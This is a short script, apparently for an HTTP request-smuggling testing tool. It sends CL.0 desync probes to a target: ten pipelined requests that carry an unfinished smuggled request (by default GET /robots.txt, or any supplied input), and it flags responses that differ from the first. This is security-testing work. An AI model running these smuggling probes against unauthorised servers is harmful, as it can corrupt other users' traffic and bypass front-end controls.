// CL.0 desync (HTTP Request Smuggler): target.req (no %s, with a Content-Length header) goes out 10 times over one connection with a smuggled request as its body (base_input, default GET /robots.txt); keeps the later responses that differ from the first in status or line count.
fn queue_requests(target, wordlists) {
    if !target.req.contains("Content-Length: ") { throw "smuggle-cl0: target.req needs a Content-Length header"; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, requests_per_connection: 100, pipeline: false, max_retries_per_request: 0 });
    // Unfinished on purpose: the next request on the connection completes it.
    let smuggled = if target.base_input == "" { "GET /robots.txt HTTP/1.1\r\nX-YzBqv: " } else { target.base_input };
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n") + 4);
    for i in 0..10 { engine.queue(head + smuggled); }
}
fn handle_response(req, interesting) {
    if req.status == 0 { return; }
    let engine = req.engine;
    let first = engine.state("first");
    if first == () {
        engine.set_state("first", [req.status, req.line_count]);
    } else if req.status != first[0] || req.line_count != first[1] {
        req.label = "smuggled";
        table.add(req);
    }
}
